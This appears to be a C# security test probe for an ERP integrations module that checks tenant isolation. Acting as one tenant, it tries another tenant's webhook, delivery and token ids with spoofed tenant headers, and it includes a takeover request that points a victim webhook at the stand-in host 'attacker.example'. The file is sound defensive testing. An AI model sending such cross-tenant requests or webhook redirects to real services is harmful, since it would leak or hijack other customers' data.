using System.Net.Http.Json;
using System.Text;
using Erp.Kernel.Security;

namespace Erp.Modules.Integrations.Webhooks;

/// <summary>
/// Tenant-isolation attack on integrations: every tenant B id is tried against every API token, webhook and
/// delivery action (read, change, remove, rotate the secret, send a test event, replay, revoke), with and
/// without tenant switch headers, in the lists' filters, and a webhook is registered naming tenant B's
/// subscription ids and events in its body. Every byte of every answer is handed back to the gate, which looks
/// for tenant B's ids and canaries (B's webhook names and addresses carry its canary).
/// </summary>
internal sealed class IntegrationsIsolationProbe : IIsolationProbe
{
    public SurfaceKind Kind => SurfaceKind.Data;

    public string Name => "integrations";

    public async Task<IsolationProbeResult> RunAsync(IsolationProbeContext context, CancellationToken cancellationToken)
    {
        var observed = new List<string>();
        var failures = new List<string>();
        var attempts = 0;

        // Tenant B reads its own subscriptions and deliveries right before the attack (reads only: the gate
        // watches B's rows for changes nobody of B's made).
        if (context.Victim is { } victim)
        {
            foreach (var path in new[] { "/api/integrations/webhooks?take=50", "/api/integrations/deliveries?take=50", "/api/integrations/tokens?take=50" })
            {
                attempts++;
                using var list = await victim.GetAsync(path, cancellationToken);
                if (!list.IsSuccessStatusCode)
                {
                    failures.Add($"tenant B could not read {path}: {(int)list.StatusCode}");
                }
            }
        }

        foreach (var id in context.VictimIds.Append(context.VictimTenantId).Distinct())
        {
            foreach (var withHeaders in new[] { false, true })
            {
                foreach (var (method, path, body) in new (HttpMethod, string, object?)[]
                {
                    (HttpMethod.Get, $"/api/integrations/webhooks/{id}", null),
                    (HttpMethod.Put, $"/api/integrations/webhooks/{id}", new { webhookName = "taken over", url = "https://attacker.example/hook", events = new[] { "integrations.webhook.ping" }, isActive = true, version = 1u }),
                    (HttpMethod.Delete, $"/api/integrations/webhooks/{id}", null),
                    (HttpMethod.Post, $"/api/integrations/webhooks/{id}/rotate-secret", null),
                    (HttpMethod.Post, $"/api/integrations/webhooks/{id}/ping", null),
                    (HttpMethod.Get, $"/api/integrations/deliveries/{id}", null),
                    (HttpMethod.Post, $"/api/integrations/deliveries/{id}/replay", null),
                    (HttpMethod.Get, $"/api/integrations/tokens/{id}", null),
                    (HttpMethod.Post, $"/api/integrations/tokens/{id}/revoke", null),
                    (HttpMethod.Get, $"/api/integrations/webhooks?filter={Uri.EscapeDataString($"id eq '{id}'")}&take=5", null),
                    (HttpMethod.Get, $"/api/integrations/deliveries?filter={Uri.EscapeDataString($"subscriptionId eq '{id}'")}&take=5", null),
                    (HttpMethod.Get, $"/api/integrations/tokens?filter={Uri.EscapeDataString($"id eq '{id}'")}&take=5", null),
                })
                {
                    using var request = new HttpRequestMessage(method, path);
                    if (body is not null)
                    {
                        request.Content = JsonContent.Create(body);
                    }
                    if (withHeaders)
                    {
                        request.Headers.TryAddWithoutValidation("X-Tenant-Id", context.VictimTenantId.ToString());
                    }
                    using var response = await context.Attacker.SendAsync(request, cancellationToken);
                    attempts++;
                    observed.Add($"{(int)response.StatusCode} {Encoding.Latin1.GetString(await response.Content.ReadAsByteArrayAsync(cancellationToken))}");
                }
            }
        }

        // Registering an address while naming tenant B in the body and the headers.
        using (var create = new HttpRequestMessage(HttpMethod.Post, "/api/integrations/webhooks")
        {
            Content = JsonContent.Create(new { webhookName = "probe", url = "https://hooks.example.com/probe", events = new[] { "integrations.webhook.ping" }, tenantId = context.VictimTenantId, subscriptionId = context.VictimIds.FirstOrDefault() }),
        })
        {
            create.Headers.TryAddWithoutValidation("X-Tenant-Id", context.VictimTenantId.ToString());
            using var response = await context.Attacker.SendAsync(create, cancellationToken);
            attempts++;
            observed.Add($"{(int)response.StatusCode} {await response.Content.ReadAsStringAsync(cancellationToken)}");
        }

        // Tenant A's own lists hold none of tenant B's rows.
        foreach (var path in new[] { "/api/integrations/webhooks?take=200", "/api/integrations/deliveries?take=200", "/api/integrations/tokens?take=200", "/api/integrations/webhooks/events" })
        {
            using var list = await context.Attacker.GetAsync(path, cancellationToken);
            attempts++;
            observed.Add($"{(int)list.StatusCode} {await list.Content.ReadAsStringAsync(cancellationToken)}");
        }
        return new IsolationProbeResult(attempts, observed) { Failures = failures };
    }
}
